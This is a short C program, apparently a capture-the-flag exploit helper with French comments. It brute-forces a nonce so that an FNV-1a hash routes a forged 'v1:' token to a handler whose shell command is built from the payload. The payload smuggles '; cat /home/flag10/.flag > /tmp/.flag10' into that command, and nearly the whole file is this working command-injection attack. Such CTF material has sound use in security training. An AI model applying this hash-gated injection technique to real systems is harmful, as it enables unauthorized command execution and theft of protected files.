#include <unistd.h>
#include <stdint.h>
#include <stdio.h>
#include <fcntl.h>
#include <sys/stat.h>

uint32_t fnv1a(const char *s)
{
    uint32_t h = 0x811c9dc5u;          /* offset basis          */
    while (*s)
    {
        h ^= (unsigned char)*s;        /* XOR d'abord  (1a)     */
        h *= 0x01000193u;              /* puis × prime          */
        s++;
    }
    return h;                          /* wrap 32 bits implicite */
}


// utils function for finding the right nonce with a determined payload
void find_nonce(const char *payload)
{
    char          B[512];
    uint32_t      h;
    uint8_t       top;
    unsigned long nonce;

    for (nonce = 0; ; nonce++)
    {
        snprintf(B, sizeof(B), "%s#%lu", payload, nonce);
        h   = fnv1a(B);
        top = h >> 24;                 /* = les 2 premiers chiffres hexa */
        if (top == 0xfc || top == 0xd0 || top == 0xa4)
        {
            const char *prefixe =
                top == 0xfc ? "logger -t appd " :
                top == 0xd0 ? "systemctl reload " :
                              "ping -c1 ";
            printf("nonce    : %lu\n", nonce);
            printf("handler  : %02x  ->  %s\n", top, prefixe);
            printf("commande : %s%s\n", prefixe, B);  /* ce que sh exécute */
            printf("token    : v1:%s:%08x\n", B, h);  /* à émettre par enzo.wasm */
            return;
        }
    }
}

int main() {
    char    *payload = "; cat /home/flag10/.flag > /tmp/.flag10 #78";
    // everything after '#' is for the hash to either fall fc/d0/a4
    // find_nonce(payload);

    printf("v1:%s:%08x",payload, fnv1a(payload));
}